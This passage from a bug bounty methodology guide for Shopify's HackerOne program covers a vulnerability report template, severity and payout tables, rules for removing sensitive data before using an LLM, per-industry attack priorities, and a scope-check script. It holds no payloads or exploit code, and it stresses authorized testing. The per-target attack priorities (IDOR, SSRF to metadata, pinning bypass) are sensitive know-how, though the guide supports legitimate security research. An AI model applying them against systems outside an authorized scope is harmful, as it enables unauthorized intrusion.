[2-3 sentences: what it is, where it is, what it allows]

## Severity
[Critical / High / Medium / Low]
CVSS: [Score] — [Vector]

## Affected URL(s)
[Exact URLs, in scope]

## Prerequisites
- Account A (attacker): [your test account]
- Account B (victim): [second test account]
- Both accounts registered at: [URL]

## Steps to Reproduce
1. Log in as Account A at [URL]
2. Navigate to [feature]
3. Perform [action] — capture request in Burp
4. Modify [parameter]: [original value] → [malicious value]
5. Forward request
6. Observe: [Account B's data returned] / [action performed on B's account]

## Expected Behavior
[What SHOULD happen]

## Actual Behavior
[What ACTUALLY happens — include response]

## Impact
[Concrete real-world harm: "An unauthenticated attacker can access any
user's billing invoices by changing the invoiceId parameter, exposing
merchant financial data without authentication."]

## Evidence
[Screenshot / Burp request-response screenshot / curl command]

## Curl Reproduction
[Right-click request in Burp → Copy as curl command]
```

### 6.2 Burp Export

- **Right-click request** in Burp → "Copy as curl command"
- Include the raw curl command — lets Shopify reproduce in 1 click
- Screenshot both the REQUEST and RESPONSE

### 6.3 Pre-Submission Checklist

```
□ Verified manually (not just automated output)
□ Reproducible from clean state with fresh accounts
□ In-scope target confirmed against program scope
□ Impact articulated clearly (not just "data is exposed")
□ Not a duplicate (searched H1 hacktivity for similar reports)
□ PoC works from a fresh browser without any special setup
□ No real user data used (only your test accounts)
□ CVSS score estimated
□ Remediation recommendation included
```

---

## PHASE 7 — REPORTING
### ⏱ Time: 30–60 min | Mode: MANUAL

### 7.1 Severity Guide

| Severity | Examples | Shopify Typical Range |
|----------|---------|----------------------|
| **Critical** | Full ATO, RCE, SQLi, cross-store data | $5,000–$25,000+ |
| **High** | IDOR (other users' data), stored XSS admin | $2,000–$10,000 |
| **Medium** | CORS + credentials, limited auth bypass | $500–$2,000 |
| **Low** | Session fixation, info disclosure | $200–$800 |
| **Info** | Missing header, no impact | Recognition only |

### 7.2 Submission Process

```
1. HackerOne → Program → Submit Report
2. Fill in:
   - Weakness type (pick the most specific one)
   - Severity (Critical/High/Medium/Low)
   - Title: [Vuln] in [Feature] on [Domain]
   - Description: copy from PoC template
3. Attach: screenshots, Burp XML, video if needed
4. Submit and monitor triager response
5. Respond within 24 hours to any questions
```

### 7.3 Report Quality Signals

**Triagers look for:**
```
✓ Clear one-line title
✓ Accurate severity
✓ Reproducible in < 5 minutes
✓ Business impact articulated (not just technical)
✓ No real user data used
✓ Scope confirmed
```

### 7.4 AI Sanitization Rules (Pillar 5) [MANDATORY]

> **When using any LLM (Claude, GPT, Gemini) for report drafting, analysis, or payload generation:**

```
╔══════════════════════════════════════════════════════════════╗
║              AI SANITIZATION RULES — NON-NEGOTIABLE          ║
╚══════════════════════════════════════════════════════════════╝

RULE 1 — NO RAW RESPONSE BLOCKS WITH REAL DATA
  ✗ NEVER: Paste actual API responses containing real user PII
            (emails, names, phone numbers, addresses)
  ✗ NEVER: Paste actual JWT tokens, session cookies, or API keys
  ✗ NEVER: Paste actual internal endpoints or server paths
            that are not yet publicly disclosed
  ✓ DO:    Sanitize all real values before pasting to any LLM

RULE 2 — GENERIC PROXY NOTATION
  Use placeholder notation in all LLM prompts:
  
  Real value → What to send to LLM
  ─────────────────────────────────────────────
  admin.shopify.com      → target.com
  Bearer eyJhbGci...     → Bearer <JWT_TOKEN>
  user@merchant.com      → victim@example.com
  gid://shopify/Order/12 → gid://app/Resource/ID
  192.168.1.50           → internal-server.local
  /api/v2/stores/98765   → /api/v2/resource/<ID>

RULE 3 — NDA & RESEARCHER STATUS PROTECTION
  Feeding real target data to public LLM windows:
  → Violates most HackerOne program NDAs
  → May constitute unauthorized disclosure
  → May void your eligibility for a bounty
  → Exposes merchant/user data unnecessarily
  → Can get your H1 account flagged

RULE 4 — SAFE USAGE PATTERNS
  ✓ SAFE: "Help me write a PoC for an IDOR where /api/orders/<ID>
           returns another user's order data"
  ✓ SAFE: "Draft a HackerOne report for a race condition in a
           discount code redemption endpoint"
  ✓ SAFE: "Generate a Turbo Intruder script for testing rate limits"
  ✗ UNSAFE: Paste raw Burp response with real merchant data
  ✗ UNSAFE: Paste actual JWT with real user info in payload
  ✗ UNSAFE: Share actual internal API URLs not yet disclosed

RULE 5 — LOCAL LLM EXCEPTION
  If you run a local model (Ollama, LM Studio, etc.):
  → Data stays on your machine → safer for real data analysis
  → Still sanitize before any cloud sync or sharing
  → Recommended for sensitive response analysis
```

---

## VDP PROFILES

### For each new target, answer these to pick your strategy:

```
Company Type      → Workflow Profile
─────────────────────────────────────────────────────────
E-commerce        → IDOR (orders, products), payment logic, OAuth
Social Platform   → IDOR (messages, profiles), stored XSS, auth
SaaS / B2B        → Privilege escalation, IDOR, API scope
Financial         → IDOR (accounts/transactions), 2FA bypass, ATO
Healthcare        → Auth bypass, IDOR (patient data), HIPAA exposure
Dev Tools / APIs  → Token scope, IDOR, GraphQL, webhook SSRF
Mobile-first      → Deep link hijacking, cert pinning bypass, local storage
Cloud Provider    → IAM misconfiguration, SSRF to metadata, bucket exposure
```

### Profile: E-COMMERCE (Shopify, Stripe, WooCommerce)
```
Priority vulns:   IDOR, ATO, OAuth bypass, payment race condition
Setup required:   2 test accounts + test store + test payment method
Key endpoints:    /admin/api, /graphql, /oauth/authorize, /checkout
Key skills:       exploiting-idor-vulnerabilities
                  testing-oauth2-implementation-flaws
                  exploiting-race-condition-vulnerabilities
Disclosure to read: https://hackerone.com/shopify → disclosures
```

### Profile: SOCIAL PLATFORM (Twitter, Facebook, Discord)
```
Priority vulns:   IDOR (messages/posts), stored XSS, CSRF
Setup required:   2 test accounts, test content
Key endpoints:    /api/messages, /api/users/{id}, /api/posts
Key skills:       testing-for-xss-vulnerabilities-with-burpsuite
                  exploiting-idor-vulnerabilities
                  performing-csrf-attack-simulation
```

### Profile: SAAS / B2B (Salesforce, HubSpot, Notion)
```
Priority vulns:   Privilege escalation, tenant isolation bypass
Setup required:   2 accounts in DIFFERENT tenants/organizations
Key endpoints:    /api/admin, /api/users, organization management
Key skills:       testing-for-broken-access-control
                  exploiting-broken-function-level-authorization
                  testing-api-for-broken-object-level-authorization
```

### Profile: GITHUB / SOURCE CODE (GitHub, GitLab, Bitbucket)
```
Priority vulns:   Repo access bypass, org escape, webhook SSRF
Setup required:   2 accounts, test org, test repos
Key endpoints:    /api/repos, /api/orgs, webhook URLs
Key skills:       exploiting-server-side-request-forgery
                  testing-for-broken-access-control
```

### Profile: MOBILE APP (iOS/Android)
```
Priority vulns:   Deep link hijacking, auth bypass, local storage
Setup required:   Device + Burp cert + Frida/objection
Key endpoints:    All API calls intercepted via Burp
Key skills:       conducting-mobile-app-penetration-test
                  performing-ios-app-security-assessment
                  intercepting-mobile-traffic-with-burpsuite
                  performing-mobile-app-certificate-pinning-bypass
```

---

## SCOPE MANAGEMENT

### Before EVERY test:

```python
# Quick scope check script
SCOPE = [
    "admin.shopify.com",
    "accounts.shopify.com",
    "partners.shopify.com",
    # ... from scope.txt
]

EXCLUDES = [
    "cdn.shopify.com",
    "community.shopify.com",
    # ... from excludes.txt
]

def is_in_scope(url):
    from urllib.parse import urlparse
    host = urlparse(url).netloc
    if any(host == e or host.endswith(f".{e}") for e in EXCLUDES):
        return False
    return any(host == s or host.endswith(f".{s}") for s in SCOPE)

# Usage:
print(is_in_scope("https://admin.shopify.com/api"))  # True
print(is_in_scope("https://cdn.shopify.com/image"))  # False
```

---

## VALIDATION RULES

```
1. HTTP STATUS ≠ VULNERABILITY
   □ 200 means "server responded" not "you have unauthorized access"
   □ Check BODY: is it your data or someone else's data?
   □ Check redirects: a 301 just means "go elsewhere"

2. TWO-ACCOUNT RULE
   □ Every finding must show Account A accessing Account B's data
   □ Your own data appearing at an unexpected endpoint ≠ vuln

3. RATE LIMIT YOURSELF
   □ Max 10 req/sec to any single endpoint
   □ Sleep between requests
   □ Never run broad automated scans without review

4. ONLY TEST YOUR OWN ACCOUNTS
   □ Dev store = your store, your test data
   □ Never involve real users or real merchants
   □ Never exfiltrate actual user data

5. VERIFY BEFORE REPORTING
   □ Reproduce from clean browser (no cached auth)
   □ Confirm with fresh accounts
   □ Confirm target is in scope
   □ Confirm not a duplicate

6. NEVER REPORT AUTOMATED OUTPUT DIRECTLY
   □ Every tool output = hypothesis, not finding
   □ Nuclei finding → manually verify in browser
   □ Python script says 200 → check what the body actually contains

7. SCOPE NEVER CHANGES
   □ Check scope file before every session
   □ When in doubt, email the program (bugbounty@target.com)
   □ Out-of-scope testing = disqualification + potential legal risk
```

---

## SESSION STARTUP CHECKLIST

```
□ 1. Read scope file (any changes?)
□ 2. Two test accounts ready (attacker + victim)
□ 3. Burp Suite running on 127.0.0.1:8080
□ 4. Browser proxied through Burp
□ 5. Autorize configured with victim's session
□ 6. Logger++ enabled
□ 7. Attack vector for this session: [IDOR / OAuth / Logic / XSS]
□ 8. Relevant cybersecurity skills open
□ 9. Note-taking file open
□ 10. Past disclosures tab open for reference
□ 11. HexStrike MCP server running (curl http://localhost:8888/)
□ 12. Zed agent ready to invoke skills
```

---

## HOW THE ZED AGENT HELPS YOU

The Zed agent (this session) can:

1. **Invoke skills:** "Help me test IDOR on this endpoint" → agent loads `exploiting-idor-vulnerabilities` skill
2. **Analyze recon output:** Paste your wayback URLs → agent identifies IDOR candidates
3. **Write scripts:** "Generate a CORS test script with my session cookie" → agent writes it
4. **Review PoC:** Paste your draft report → agent reviews for completeness
5. **Guide chaining:** "I found X, what else can I chain?" → agent suggests chains

**How to trigger:**
```
"Help me test [VULNERABILITY TYPE] on [TARGET]"
"Analyze this response: [paste response]"
"Write a script to test [SPECIFIC THING]"
"Review my PoC report: [paste PoC]"
"What should I chain with [THIS BUG]?"
```

---

*Sources: jhaddix/TBHM · HuntBook 2026 · NahamSec methodology · Bugcrowd systemic vs manual research*
*Real paid disclosures: Shopify $22,500 ATO · $800 ATO · $500 session bug · GraphQL IDOR (2024)*
*jhaddix fast testing checklist (gist/jhaddix) · jhaddix auth/session checklist*
*Version 2.1 | 2026-06-18 — Added: HTTP/2 SPA, Referer leakage, X-header mining, AI sanitization rules*
